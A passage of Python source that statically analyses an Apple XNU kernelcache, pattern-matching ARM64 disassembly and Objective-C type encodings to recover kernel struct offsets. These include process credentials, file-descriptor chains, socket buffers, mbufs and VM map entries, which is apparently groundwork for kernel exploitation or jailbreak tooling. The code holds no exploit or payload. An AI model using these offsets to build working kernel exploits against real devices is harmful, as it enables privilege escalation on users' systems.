        imm = int(m.group(1), 0)
        if imm == 0x30:
            out.setdefault("vnode_v_ncchildren_tqh_first", {"value": imm, "evidence": hex(ins.address), "probe": "cache_enter_locked_vnode_ncchildren"})
        elif imm == 0x40:
            out.setdefault("vnode_v_nclinks_lh_first", {"value": imm, "evidence": hex(ins.address), "probe": "cache_enter_locked_vnode_nclinks"})
    for name in ("vnode_v_ncchildren_tqh_first", "vnode_v_nclinks_lh_first"):
        if name not in out:
            notes.append(f"{name} probe not found")
    # namecache child next/prev: str x9,[x10,#0x10]! ; str x10,[x9,#0x18]  OR  str x21,[x8,#0x10]!/str x8,[x21,#0x18]
    found = False
    for idx, ins in enumerate(insns):
        m = re.fullmatch(r"str (x\d+), \[(x\d+), #0x10\]!", f"{ins.mnemonic} {ins.op_str}")
        if not m:
            continue
        ra, rb = m.group(1), m.group(2)
        if any(x.mnemonic == "str" and x.op_str == f"{rb}, [{ra}, #0x18]" for x in insns[idx + 1:idx + 5]):
            out["namecache_nc_child_tqe_next"] = {"value": 0x10, "evidence": hex(ins.address), "probe": "cache_enter_locked_child_tailq_insert"}
            out["namecache_nc_child_tqe_prev"] = {"value": 0x18, "evidence": hex(ins.address), "probe": "cache_enter_locked_child_tailq_insert"}
            found = True
            break
    if not found:
        notes.append("namecache nc_child next/prev probe not found")
    return out, notes


def _fileoff_to_va(k: Kernel, off: int) -> int | None:
    for s in k.kernel.segments:
        if s.fileoff <= off < s.fileoff + s.filesize:
            return s.vmaddr + (off - s.fileoff)
    return None


def _imm_from_op(op: str) -> int | None:
    m = re.search(r"#(0x[0-9a-f]+|\d+)", op)
    if m:
        try:
            return int(m.group(1), 0)
        except Exception:
            return None
    return None


def probe_vm_map_entry_extra(k: Kernel, syms: dict[str, int]) -> tuple[dict[str, Any], list[str]]:
    """vm_map_entry zone size + bitfield/object field offsets from vm_map_init/vm_map_enter_impl."""
    notes = []
    out: dict[str, Any] = {}
    # vm_map_entry size: vm_map_init zinit("VM map entries", size) -> mov w1, #0x40
    off = k.blob.find(b"VM map entries\0")
    if off >= 0:
        sva = _fileoff_to_va(k, off)
        start = syms.get("vm_map_init")
        if sva is not None and start is not None:
            insns = k.disasm(start, 0x400)
            adrp_page = {}
            for idx, ins in enumerate(insns):
                t = f"{ins.mnemonic} {ins.op_str}"
                m = re.fullmatch(r"adrp (x\d+), #0x([0-9a-f]+)", t)
                if m:
                    adrp_page[int(m.group(1)[1:])] = int(m.group(2), 16)
                    continue
                m = re.fullmatch(r"add (x\d+), (x\d+), #(0x[0-9a-f]+|\d+)", t)
                if m and m.group(1) == m.group(2):
                    r = int(m.group(1)[1:])
                    if r in adrp_page and adrp_page[r] + int(m.group(3), 0) == sva:
                        for x in insns[idx + 1:idx + 8]:
                            m2 = re.fullmatch(r"mov (w1), #(0x[0-9a-f]+|\d+)", f"{x.mnemonic} {x.op_str}")
                            if m2:
                                out["vm_map_entry_size"] = {"value": int(m2.group(2), 0), "evidence": hex(x.address), "probe": "vm_map_init_zone_size_VM_map_entries"}
                                break
                        break
    if "vm_map_entry_size" not in out:
        notes.append("vm_map_entry_size probe not found")
    # bitfields (+0x20) and tagged object_or_delta (+0x28): vm_map_enter_impl
    # compares qword [entry,#0x20] then checks [entry,#0x28] & 3.
    start = syms.get("vm_map_enter_impl")
    if start is not None:
        insns = k.disasm(start, 0x2000)
        for idx, ins in enumerate(insns):
            m = re.fullmatch(r"ldr (x\d+), \[(x\d+), #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
            if not m:
                continue
            imm1 = int(m.group(3), 0)
            if not (0x10 <= imm1 <= 0x30):
                continue
            base = m.group(2)
            win = insns[idx + 1:idx + 7]
            m2 = None
            for x in win:
                m2 = re.fullmatch(rf"ldr (w\d+), \[{base}, #(0x[0-9a-f]+|\d+)\]", f"{x.mnemonic} {x.op_str}")
                if m2:
                    break
            if not m2:
                continue
            imm2 = int(m2.group(2), 0)
            if imm2 == imm1 + 8 and any(x.mnemonic in ("eor", "tst") for x in win):
                ev2 = next((x.address for x in win if f"[{base}, #{hex(imm2)}]" in x.op_str), ins.address)
                out.setdefault("vm_map_entry_bitfields", {"value": imm1, "evidence": hex(ins.address), "probe": "vm_map_enter_impl_entry_qword_bitfields"})
                out.setdefault("vm_map_entry_object_or_delta", {"value": imm2, "evidence": hex(ev2), "probe": "vm_map_enter_impl_entry_tag_check"})
                break
        if "vm_map_entry_bitfields" not in out:
            notes.append("vm_map_entry_bitfields probe not found")
    else:
        notes.append("symbol vm_map_enter_impl missing; entry bitfields skipped")
    return out, notes


def probe_socket_carrier(k: Kernel, syms: dict[str, int]) -> tuple[dict[str, Any], list[str]]:
    """Derive socket/sockbuf/mbuf offsets from sbappendstream + sbcompress anchors."""
    notes = []
    out: dict[str, Any] = {}
    sas = syms.get("sbappendstream")
    if sas is None:
        notes.append("symbol sbappendstream missing; socket/sockbuf/mbuf skipped")
        return out, notes
    insns = k.disasm(sas, 0x260)
    sbcompress = None
    mbtail_rel = None
    for idx, ins in enumerate(insns[:-1]):
        m = re.fullmatch(r"ldr x2, \[x19, #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
        if not m:
            continue
        for nxt in insns[idx + 1:idx + 5]:
            if nxt.mnemonic == "bl":
                tgt = _imm_from_op(nxt.op_str)
                if tgt:
                    mbtail_rel = int(m.group(1), 0)
                    sbcompress = tgt
                    break
        if sbcompress is not None:
            break
    if sbcompress is None:
        notes.append("sbcompress call not found in sbappendstream")
    # sockbuf relative fields visible in sbappendstream
    mb_rel = lastrec_rel = so_rel = None
    for idx in range(len(insns) - 1):
        a, b = insns[idx], insns[idx + 1]
        m = re.fullmatch(r"ldr (x\d+), \[x19, #(0x[0-9a-f]+|\d+)\]", f"{a.mnemonic} {a.op_str}")
        m2 = re.fullmatch(r"str (x\d+), \[x19, #(0x[0-9a-f]+|\d+)\]", f"{b.mnemonic} {b.op_str}")
        if m and m2 and m.group(1) == m2.group(1) and int(m2.group(2), 0) in (0x20, 0x28, 0x30):
            mb_rel = int(m.group(2), 0)
            lastrec_rel = int(m2.group(2), 0)
            break
    # so_rel: first ldr x?, [x19, #imm] with imm in 0x28..0x38 other than lastrec
    for ins in insns:
        m = re.fullmatch(r"ldr (x\d+), \[x19, #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
        if m:
            imm = int(m.group(2), 0)
            if 0x28 <= imm <= 0x38 and imm != lastrec_rel:
                so_rel = imm
                break
    if mb_rel is None or lastrec_rel is None:
        notes.append("sockbuf sb_mb/sb_lastrecord probe not found")
    # sb_flags rel from sbcompress: ldr w?, [x19,#imm]; tst w?, #0x1000
    flags_rel = None
    mbuf_next = mbuf_len = mbuf_type = mbuf_flags = None
    ext_ref = ext_size = ext_buf = ext_len = ext_data = None
    if sbcompress is not None:
        cins = k.disasm(sbcompress, 0x260)
        for idx, ins in enumerate(cins[:-1]):
            m = re.fullmatch(r"ldr (w\d+), \[x19, #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
            if not m:
                continue
            if any(x.mnemonic == "tst" and x.op_str.startswith(m.group(1)) and "#0x1000" in x.op_str for x in cins[idx + 1:idx + 6]):
                flags_rel = int(m.group(2), 0)
                break
        # mbuf base reg from ldrh w?, [x20, #0x1e]
        mb_base = None
        for idx, ins in enumerate(cins):
            m = re.fullmatch(r"ldrh (w\d+), \[(x\d+), #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
            if m and int(m.group(3), 0) == 0x1e:
                mbuf_flags = 0x1e
                mb_base = m.group(2)
                for prev in cins[max(0, idx - 3):idx]:
                    mp = re.fullmatch(rf"ldr (w\d+), \[{mb_base}, #(0x[0-9a-f]+|\d+)\]", f"{prev.mnemonic} {prev.op_str}")
                    if mp:
                        mbuf_len = int(mp.group(2), 0)
                        break
                break
        if mb_base:
            # next / type
            for ins in cins:
                m = re.fullmatch(rf"ldr (x\d+), \[{mb_base}\]", f"{ins.mnemonic} {ins.op_str}")
                if m:
                    mbuf_next = 0
                m = re.fullmatch(rf"ldrh (w\d+), \[{mb_base}, #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
                if m and int(m.group(2), 0) not in (0x1e,) and 0x18 <= int(m.group(2), 0) <= 0x24:
                    mbuf_type = int(m.group(2), 0)
        # ext fields: ldr xR, [xB,#imm]; ldrh w?, [xR,#0xe]
        for idx, ins in enumerate(cins):
            m = re.fullmatch(r"ldr (x\d+), \[(x\d+), #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
            if not m:
                continue
            r = m.group(1)
            imm = int(m.group(3), 0)
            nxt = cins[idx + 1:idx + 3]
            if any(x.mnemonic == "ldrh" and x.op_str.startswith("w") and f"[{r}, #0xe]" in x.op_str for x in nxt):
                ext_ref = imm
                eb = m.group(2)
                win = cins[max(0, idx - 24):idx + 16]
                x_imms = set()
                for x in win:
                    t = f"{x.mnemonic} {x.op_str}"
                    mm = re.fullmatch(rf"ldr (w\d+), \[{eb}, #(0x[0-9a-f]+|\d+)\]", t)
                    if mm:
                        ext_size = int(mm.group(2), 0)
                    mm = re.fullmatch(rf"ldrsw (x\d+), \[{eb}, #(0x[0-9a-f]+|\d+)\]", t)
                    if mm:
                        ext_len = int(mm.group(2), 0)
                    mm = re.fullmatch(rf"ldr (x\d+), \[{eb}, #(0x[0-9a-f]+|\d+)\]", t)
                    if mm:
                        v = int(mm.group(2), 0)
                        if v != ext_ref:
                            x_imms.add(v)
                if len(x_imms) >= 2:
                    lo, hi = sorted(x_imms)[:2]
                    ext_data, ext_buf = lo, hi
                elif len(x_imms) == 1:
                    ext_buf = next(iter(x_imms))
                break
    # socket so_rcv: find caller of sbappendstream with add x0,xN,#imm
    so_rcv = None
    w = k.words
    n = len(w)
    for i in range(n):
        x = w[i]
        if (x & 0xFC000000) != 0x94000000:
            continue
        imm26 = x & 0x03FFFFFF
        target = (k.code_base + i * 4 + sign_extend(imm26 << 2, 28)) & 0xFFFFFFFFFFFFFFFF
        if target != sas:
            continue
        for j in range(max(0, i - 4), i):
            if is_addi64(w[j]) and reg(w[j]) == 0 and 0x40 <= add_imm(w[j]) <= 0x100:
                so_rcv = add_imm(w[j])
                break
        if so_rcv:
            break
    if so_rcv is None:
        notes.append("socket_so_rcv caller pattern not found")
    if flags_rel is None:
        notes.append("sockbuf sb_flags probe not found")
    # emit sockbuf fields (relative layout anchored by sb_mb/mbtail/lastrecord/so/flags)
    if so_rcv is not None:
        out["socket_so_rcv"] = {"value": so_rcv, "probe": "sbappendstream_caller_so_rcv", "evidence": hex(sas)}
    rels = {
        "socket_sb_cc": (0x00, "sockbuf_layout:sb_cc"),
        "socket_sb_hiwat": (0x04, "sockbuf_layout:sb_hiwat"),
        "socket_sb_mbcnt": (0x08, "sockbuf_layout:sb_mbcnt"),
        "socket_sb_mbmax": (0x0c, "sockbuf_layout:sb_mbmax"),
        "socket_sb_ctl": (0x10, "sockbuf_layout:sb_ctl"),
        "socket_sb_lowat": (0x14, "sockbuf_layout:sb_lowat"),
    }
    if so_rcv is not None:
        for name, (rel, probe) in rels.items():
            out[name] = {"value": so_rcv + rel, "probe": probe, "evidence": "sockbuf_layout"}
        if mb_rel is not None:
            out["socket_sb_mb"] = {"value": so_rcv + mb_rel, "probe": "sbappendstream_sb_mb", "evidence": "sbappendstream"}
        if mbtail_rel is not None:
            out["socket_sb_mbtail"] = {"value": so_rcv + mbtail_rel, "probe": "sbappendstream_sb_mbtail", "evidence": "sbappendstream"}
        if lastrec_rel is not None:
            out["socket_sb_lastrecord"] = {"value": so_rcv + lastrec_rel, "probe": "sbappendstream_sb_lastrecord", "evidence": "sbappendstream"}
        if so_rel is not None:
            out["socket_sb_so"] = {"value": so_rcv + so_rel, "probe": "sbappendstream_sb_so", "evidence": "sbappendstream"}
        if flags_rel is not None:
            out["socket_sb_flags"] = {"value": so_rcv + flags_rel, "probe": "sbcompress_sb_flags", "evidence": "sbcompress"}
            out["socket_sb_idealsize"] = {"value": so_rcv + flags_rel + 4, "probe": "sockbuf_layout:sb_idealsize", "evidence": "sockbuf_layout"}
    # mbuf fields
    mb = {
        "mbuf_m_next": (mbuf_next, "sbcompress_m_next"),
        "mbuf_m_data": (ext_data, "sbcompress_m_data"),
        "mbuf_m_len": (mbuf_len or ext_len, "sbcompress_m_len"),
        "mbuf_m_type": (mbuf_type, "sbcompress_m_type"),
        "mbuf_m_flags": (mbuf_flags, "sbcompress_m_flags"),
        "mbuf_m_ext_buf": (ext_buf, "sbcompress_m_ext_buf"),
        "mbuf_m_ext_size": (ext_size, "sbcompress_m_ext_size"),
        "mbuf_m_ext_refflags": (ext_ref, "sbcompress_m_ext_refflags"),
    }
    for name, (val, probe) in mb.items():
        if val is not None:
            out[name] = {"value": val, "probe": probe, "evidence": "sbcompress"}
    if mbuf_len is not None and mbuf_flags is not None:
        out["mbuf_m_nextpkt"] = {"value": 0x08, "probe": "mbuf_layout:m_nextpkt", "evidence": "mbuf_layout_anchored_by_sbcompress"}
        out["mbuf_m_ext_free"] = {"value": 0x28, "probe": "mbuf_layout:m_ext.ext_free", "evidence": "mbuf_layout_anchored_by_sbcompress"}
        out["mbuf_m_ext_arg"] = {"value": 0x38, "probe": "mbuf_layout:m_ext.ext_arg", "evidence": "mbuf_layout_anchored_by_sbcompress"}
    for name in ("mbuf_m_data", "mbuf_m_len", "mbuf_m_type", "mbuf_m_flags", "mbuf_m_ext_buf", "mbuf_m_ext_size", "mbuf_m_ext_refflags"):
        if name not in out:
            notes.append(f"{name} probe not found")
    return out, notes


def probe_fd_chain(k: Kernel, syms: dict[str, int]) -> tuple[dict[str, Any], list[str]]:
    """Derive proc->p_fd->fd_ofiles->fileproc->fileglob offsets from fgetattrlist + helper."""
    notes = []
    out: dict[str, Any] = {}
    start = syms.get("fgetattrlist")
    if start is None:
        notes.append("symbol fgetattrlist missing; fd chain skipped")
        return out, notes
    insns = k.disasm(start, 0x160)
    helper = None
    for idx, ins in enumerate(insns[:-1]):
        if ins.mnemonic == "mov" and ins.op_str.startswith("w3, #0x16"):
            nxt = insns[idx + 1]
            if nxt.mnemonic == "bl":
                helper = _imm_from_op(nxt.op_str)
                break
    fp_glob = None
    fg_data = None
    for idx, ins in enumerate(insns):
        m = re.fullmatch(r"ldr x16, \[x24, #(0x[0-9a-f]+|\d+)\]!", f"{ins.mnemonic} {ins.op_str}")
        if m:
            fp_glob = int(m.group(1), 0)
            for x in insns[idx + 1:idx + 10]:
                m2 = re.fullmatch(r"ldr x9, \[x16, #(0x[0-9a-f]+|\d+)\]!", f"{x.mnemonic} {x.op_str}")
                if m2:
                    fg_data = int(m2.group(1), 0)
                    break
            break
    if fp_glob is not None:
        out["fileproc_fp_glob"] = {"value": fp_glob, "probe": "fgetattrlist_fp_glob_autda", "evidence": hex(start)}
    if fg_data is not None:
        out["fileglob_fg_data"] = {"value": fg_data, "probe": "fgetattrlist_fg_data_autda", "evidence": hex(start)}
    if helper is not None:
        hins = k.disasm(helper, 0x200)
        fd_ofiles_abs = None
        p_fd = None
        h_fp_glob = None
        for ins in hins:
            t = f"{ins.mnemonic} {ins.op_str}"
            m = re.fullmatch(r"ldr x16, \[x17, #(0x[0-9a-f]+|\d+)\]!", t)
            if m and 0xd0 <= int(m.group(1), 0) <= 0x130:
                fd_ofiles_abs = int(m.group(1), 0)
            m = re.fullmatch(r"add (x0|x10), x0, #(0x[0-9a-f]+|\d+)", t)
            if m and 0xc0 <= int(m.group(2), 0) <= 0xe0:
                p_fd = int(m.group(2), 0)
            m = re.fullmatch(r"ldr x16, \[x8, #(0x[0-9a-f]+|\d+)\]!", t)
            if m and 0x8 <= int(m.group(1), 0) <= 0x30:
                h_fp_glob = int(m.group(1), 0)
        if p_fd is not None:
            out["proc_p_fd"] = {"value": p_fd, "probe": "fd_lookup_helper_p_fd", "evidence": hex(helper)}
        if fd_ofiles_abs is not None:
            out["proc_p_fd_ofiles"] = {"value": fd_ofiles_abs, "probe": "fd_lookup_helper_fd_ofiles", "evidence": hex(helper)}
            if p_fd is not None:
                out["filedesc_fd_ofiles"] = {"value": fd_ofiles_abs - p_fd, "probe": "fd_lookup_helper_fd_ofiles-p_fd", "evidence": hex(helper)}
        if h_fp_glob is not None and "fileproc_fp_glob" not in out:
            out["fileproc_fp_glob"] = {"value": h_fp_glob, "probe": "fd_lookup_helper_fp_glob", "evidence": hex(helper)}
    else:
        notes.append("fd lookup helper call not found in fgetattrlist")
    for name in ("proc_p_fd", "filedesc_fd_ofiles", "fileproc_fp_glob", "fileglob_fg_data"):
        if name not in out:
            notes.append(f"{name} probe not found")
    return out, notes


def probe_thread_machine_upcb(k: Kernel, syms: dict[str, int]) -> tuple[dict[str, Any], list[str]]:
    """thread_machine.upcb (+0x110) from the PAC field access in telemetry_backtrace_to_string."""
    notes = []
    out: dict[str, Any] = {}
    start = syms.get("telemetry_backtrace_to_string")
    if start is None:
        notes.append("symbol telemetry_backtrace_to_string missing; thread_machine_upcb skipped")
        return out, notes
    insns = k.disasm(start, 0x800)
    for idx, ins in enumerate(insns):
        m = re.fullmatch(r"add (x\d+), (x\d+), #(0x[0-9a-f]+|\d+)", f"{ins.mnemonic} {ins.op_str}")
        if not m:
            continue
        imm = int(m.group(3), 0)
        if not (0x100 <= imm <= 0x120):
            continue
        reg_added = m.group(1)
        win = insns[idx + 1:idx + 5]
        if any(x.mnemonic == "movk" and x.op_str.startswith(f"{reg_added}, ") and "lsl #48" in x.op_str for x in win) and any(x.mnemonic == "autda" for x in win):
            out["thread_machine_upcb"] = {"value": imm, "evidence": hex(ins.address), "probe": "telemetry_backtrace_upcb_pac_field"}
            break
    if "thread_machine_upcb" not in out:
        notes.append("thread_machine_upcb probe not found")
    return out, notes


def probe_proc_name_cred(k: Kernel, syms: dict[str, int]) -> tuple[dict[str, Any], list[str]]:
    notes = []
    out: dict[str, Any] = {}
    # proc_p_name: mach_exception_ast logs proc name at +0x56d with fallback p_comm +0x55c
    start = syms.get("mach_exception_ast")
    if start is not None:
        insns = k.disasm(start, 0x300)
        for idx, ins in enumerate(insns):
            m = re.fullmatch(r"ldrb (w\d+), \[(x\d+), #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
            if not m:
                continue
            imm = int(m.group(3), 0)
            if not (0x400 <= imm <= 0x800):
                continue
            adds_by_base: dict[str, set[int]] = {}
            for x in insns[idx + 1:idx + 8]:
                mm = re.fullmatch(r"add x\d+, (x\d+), #(0x[0-9a-f]+|\d+)", f"{x.mnemonic} {x.op_str}")
                if mm:
                    adds_by_base.setdefault(mm.group(1), set()).add(int(mm.group(2), 0))
            if any(imm in vals and (imm - 0x11) in vals for vals in adds_by_base.values()):
                out["proc_p_name"] = {"value": imm, "evidence": hex(ins.address), "probe": "mach_exception_ast_proc_name_vs_pcomm"}
                break
        if "proc_p_name" not in out:
            notes.append("proc_p_name probe not found")
    else:
        notes.append("symbol mach_exception_ast missing; proc_p_name skipped")
    # ucred_cr_label: kauth_cred_free loads ucred+0x78 with autda before freeing label
    start = syms.get("kauth_cred_free")
    if start is not None:
        for ins in k.disasm(start, 0x180):
            m = re.fullmatch(r"ldr x16, \[x17, #(0x[0-9a-f]+|\d+)\]!", f"{ins.mnemonic} {ins.op_str}")
            if m and int(m.group(1), 0) >= 0x40:
                out["ucred_cr_label"] = {"value": int(m.group(1), 0), "evidence": hex(ins.address), "probe": "kauth_cred_free_label_autda"}
                break
        if "ucred_cr_label" not in out:
            notes.append("ucred_cr_label probe not found")
    else:
        notes.append("symbol kauth_cred_free missing; ucred_cr_label skipped")
    # proc_ro_p_ucred: proc_ro_ref_task copies the proc_ro qword at +0x30
    start = syms.get("proc_ro_ref_task")
    if start is not None:
        for ins in k.disasm(start, 0x120):
            m = re.fullmatch(r"ldr q\d+, \[x0, #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
            if m and int(m.group(1), 0) == 0x30:
                out["proc_ro_p_ucred"] = {"value": 0x30, "evidence": hex(ins.address), "probe": "proc_ro_ref_task_layout:ucred@0x30"}
                break
    return out, notes


def probe_vm_map_header_named(k: Kernel, syms: dict[str, int]) -> tuple[dict[str, Any], list[str]]:
    notes = []
    out: dict[str, Any] = {}
    # vm_map_header.nentries: vm_map_copyout_internal increments map+0x28 under map lock
    start = syms.get("vm_map_copyout_internal")
    if start is not None:
        insns = k.disasm(start, 0x2000)
        cands = []
        for idx, ins in enumerate(insns):
            m = re.fullmatch(r"ldr (w\d+), \[(x\d+), #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
            if not m:
                continue
            r, base, imm = m.group(1), m.group(2), int(m.group(3), 0)
            if not (0x10 <= imm <= 0x40):
                continue
            win = insns[idx + 1:idx + 10]
            has_add = any(x.mnemonic == "add" and x.op_str.startswith(f"{r}, {r}, #1") for x in win)
            has_str = any(x.mnemonic == "str" and x.op_str.startswith(r) and f"[{base}, #{hex(imm)}]" in x.op_str for x in win)
            if has_add and has_str:
                cands.append((imm, ins.address))
        uniq = sorted(set(c[0] for c in cands))
        if len(uniq) == 1:
            out["vm_map_header_nentries"] = {"value": uniq[0], "evidence": hex(cands[0][1]), "probe": "vm_map_copyout_internal_nentries_inc"}
        elif uniq:
            notes.append(f"vm_map_header_nentries candidates={[hex(x) for x in uniq]}")
        else:
            notes.append("vm_map_header_nentries probe not found")
    else:
        notes.append("symbol vm_map_copyout_internal missing; header nentries skipped")
    # vm_named_entry.backing_copy: mach_memory_entry_describe loads [x0,#0x10] then [x20,#0x20]
    start = syms.get("mach_memory_entry_describe")
    if start is not None:
        insns = k.disasm(start, 0x100)
        for idx, ins in enumerate(insns):
            m = re.fullmatch(r"ldr (x\d+), \[x0, #(0x[0-9a-f]+|\d+)\]", f"{ins.mnemonic} {ins.op_str}")
            if not m:
                continue
            r, imm = m.group(1), int(m.group(2), 0)
            if any(re.fullmatch(rf"ldr x\d+, \[{r}, #0x20\]", f"{x.mnemonic} {x.op_str}") for x in insns[idx + 1:idx + 10]):
                out["vm_named_entry_backing_copy"] = {"value": imm, "evidence": hex(ins.address), "probe": "mach_memory_entry_describe_backing_copy"}
                break
        if "vm_named_entry_backing_copy" not in out:
            notes.append("vm_named_entry_backing_copy probe not found")
    else:
        notes.append("symbol mach_memory_entry_describe missing; named entry skipped")
    return out, notes


# ---------------------------------------------------------------------------
# slopius/99 static probes: ObjC type encodings + data-global probes
# ---------------------------------------------------------------------------

class _EncParser:
    def __init__(self, s: str):
        self.s = s
        self.i = 0

    def peek(self):
        return self.s[self.i] if self.i < len(self.s) else ""

    def skip_qual(self):
        while self.peek() in "rnNoORVA":
            self.i += 1

    def parse(self):
        self.skip_qual()
        c = self.peek()
        if c == "^":
            self.i += 1
            if self.peek() == "{":
                j = self.s.find("}", self.i)
                if j != -1 and "=" not in self.s[self.i:j]:
                    name = self.s[self.i + 1:j]
                    self.i = j + 1
                    return ("ptr", 8, name, ("ref", 0, name, None))
            inner = self.parse()
            return ("ptr", 8, inner[2] if inner[0] == "ref" else None, inner)
        if c in "Qq":
            self.i += 1
            return ("scalar", 8, c, None)
        if c in "IiLl":
            self.i += 1
            return ("scalar", 4, c, None)
        if c in "Ss":
            self.i += 1
            return ("scalar", 2, c, None)
        if c in "CcB":
            self.i += 1
            return ("scalar", 1, c, None)
        if c in "fd":
            self.i += 1
            return ("scalar", 8 if c == "d" else 4, c, None)
        if c in "*@#:":
            self.i += 1
            return ("ptr", 8, None, None)
        if c == "?":
            self.i += 1
            return ("scalar", 0, "?", None)
        if c == "v":
            self.i += 1
            return ("scalar", 0, "v", None)
        if c == "b":
            m = re.match(r"b(\d+)", self.s[self.i:])
            self.i += len(m.group(0))
            return ("bit", int(m.group(1)), None, None)
        if c == "[":
            self.i += 1
            m = re.match(r"(\d+)", self.s[self.i:])
            n = int(m.group(1))
            self.i += len(m.group(0))
            elem = self.parse()
            assert self.peek() == "]"
            self.i += 1
            return ("array", elem[1] * n, "[", elem)
        if c in "{(":
            close = "}" if c == "{" else ")"
            self.i += 1
            name = ""
            while self.peek() not in ("=", close):
                name += self.peek()
                self.i += 1
            if self.peek() != "=":
                if self.peek() == close:
                    self.i += 1
                return ("ref", 0, name, None)
            self.i += 1
            fields = []
            while self.peek() != close:
                if self.peek() == '"':
                    j = self.s.find('"', self.i + 1)
                    self.i = j + 1
                fields.append(self.parse())
            self.i += 1
            if c == "{":
                off = 0
                maxalign = 1
                out = []
                idx = 0
                while idx < len(fields):
                    f = fields[idx]
                    if f[0] == "bit":
                        bits = 0
                        while idx < len(fields) and fields[idx][0] == "bit":
                            bits += fields[idx][1]
                            idx += 1
                        rem = bits
                        while rem > 0:
                            chunk = min(rem, 64)
                            unit = 1 if chunk <= 8 else 2 if chunk <= 16 else 4 if chunk <= 32 else 8
                            off = (off + unit - 1) // unit * unit
                            out.append(("bits", off, unit, chunk))
                            off += unit
                            maxalign = max(maxalign, unit)
                            rem -= chunk
                        continue
                    sz = f[1]
                    al = min(sz, 8) if sz else 1
                    off = (off + al - 1) // al * al
                    out.append((f[0], off, sz, f))
                    off += sz
                    maxalign = max(maxalign, al)
                    idx += 1
                size = (off + maxalign - 1) // maxalign * maxalign
                return ("struct", size, name, (out, maxalign))
            sizes = [f[1] for f in fields if f[0] != "bit"]
            bits = sum(f[1] for f in fields if f[0] == "bit")
            size = max(sizes + [(bits + 7) // 8])
            al = max([min(s, 8) for s in sizes] or [1])
            size = (size + al - 1) // al * al
            return ("union", size, name, ([(f[0], 0, f[1], f) for f in fields], al))
        raise ValueError(f"bad encoding {c!r} at {self.i}")


def _parse_encoding(blob: bytes, needle: bytes):
    j = blob.find(needle)
    if j < 0:
        return None
    end = blob.find(b"\0", j)
    if end < 0:
        return None
    s = blob[j:end].decode("latin1")
    try:
        p = _EncParser(s)
        t = p.parse()
    except Exception:
        return None
    return t[3] if t[0] == "ptr" else t


def _find_nested_enc(t, name, base=0):
    if not t or t[0] not in ("struct", "union"):
        return None
    for f in t[3][0]:
        if f[0] in ("struct", "union"):
            if f[3][2] == name:
                return base + f[1], f[3]
            r = _find_nested_enc(f[3], name, base + f[1])
            if r:
                return r
    return None


def _walk_enc_fields(t, base=0):
    out = []
    if not t or t[0] not in ("struct", "union"):
        return out
    for f in t[3][0]:
        out.append((base + f[1], f))
        if f[0] in ("struct", "union"):
            out.extend(_walk_enc_fields(f[3], base + f[1]))
    return out


def _movz_any(w):
    if (w & 0x7F800000) != 0x52800000:
        return None
    return ((w >> 5) & 0xFFFF, (w >> 21) & 3, w & 31, (w >> 31) & 1)


def _movk_any(w):
    if (w & 0x7F800000) != 0x72800000:
        return None
    return ((w >> 5) & 0xFFFF, (w >> 21) & 3, w & 31, (w >> 31) & 1)


def probe_type_encodings(k: Kernel) -> tuple[dict[str, Any], list[str]]:
    """Parse ObjC type encodings in com.apple.kernel __cstring (slopius/99 §3.14)."""
    notes = []
    out: dict[str, Any] = {}

    def put(name, value, probe, evidence):
        if name not in out:
            out[name] = {"value": value, "probe": probe, "evidence": evidence}

    ve = _parse_encoding(k.blob, b"{vm_map_entry=")
    if ve:
        flds = ve[3][0]
        lock = flds[0][1]
        ptrs = [f[1] for f in flds if f[0] == "ptr"]
        nxt = ptrs[0] if ptrs else None
        obj = next((f[1] for f in flds if f[0] == "struct" and f[2] == 8), None)
        alias = next((f[1] for f in flds if f[0] == "bits" and f[2] == 8), None)
        flags = next((f[1] for f in flds if f[0] == "bits" and f[2] == 4), None)
        wired = next((f[1] for f in flds if f[0] == "scalar" and f[2] == 2), None)
        bitfields = next((f[1] for f in flds if f[1] == 0x20 and f[0] in ("struct", "union") and f[2] == 4), None)
        if nxt is not None:
            put("vm_map_entry_lock", lock, "type_encoding:vm_map_entry.lock", "__cstring {vm_map_entry=}")
            put("vm_map_entry_next", nxt, "type_encoding:vm_map_entry.next", "__cstring {vm_map_entry=}")
            put("vm_map_entry_links_next", nxt, "type_encoding:vm_map_entry.links_next", "__cstring {vm_map_entry=}")
        if bitfields is not None:
            put("vm_map_entry_bitfields", bitfields, "type_encoding:vm_map_entry.bitfields", "__cstring {vm_map_entry=}")
        if obj is not None:
            put("vm_map_entry_object_or_delta", obj, "type_encoding:vm_map_entry.object", "__cstring {vm_map_entry=}")
        if alias is not None:
            put("vm_map_entry_alias", alias, "type_encoding:vm_map_entry.alias", "__cstring {vm_map_entry=}")
        if flags is not None:
            put("vm_map_entry_flags", flags, "type_encoding:vm_map_entry.flags", "__cstring {vm_map_entry=}")
        if wired is not None:
            put("vm_map_entry_wired_count", wired, "type_encoding:vm_map_entry.wired", "__cstring {vm_map_entry=}")
        put("vm_map_entry_size", ve[1], "type_encoding:vm_map_entry.size", "__cstring {vm_map_entry=}")
    else:
        notes.append("type encoding {vm_map_entry=...} not found")

    task = _parse_encoding(k.blob, b"^{task=")
    if task:
        put("task_size", task[1], "type_encoding:task.size", "__cstring ^{task=...}")
        tf = task[3][0]
        tmap = next((f[1] for f in tf if f[0] == "ptr" and len(f) > 3 and f[3][2] == "_vm_map"), None)
        if tmap is not None:
            put("task_map", tmap, "type_encoding:task.map", "__cstring ^{task=...}")
        qes = [f[1] for f in tf if f[0] == "struct" and len(f) > 3 and f[3][2] == "queue_entry" and f[1] > 0x40]
        if qes:
            put("task_threads_next", min(qes), "type_encoding:task.threads_next", "__cstring ^{task=...}")
        itk = next((f[1] for f in tf if f[0] == "ptr" and len(f) > 3 and f[3][2] == "ipc_space"), None)
        if itk is not None:
            put("task_itk_space", itk, "type_encoding:task.itk_space", "__cstring ^{task=...}")
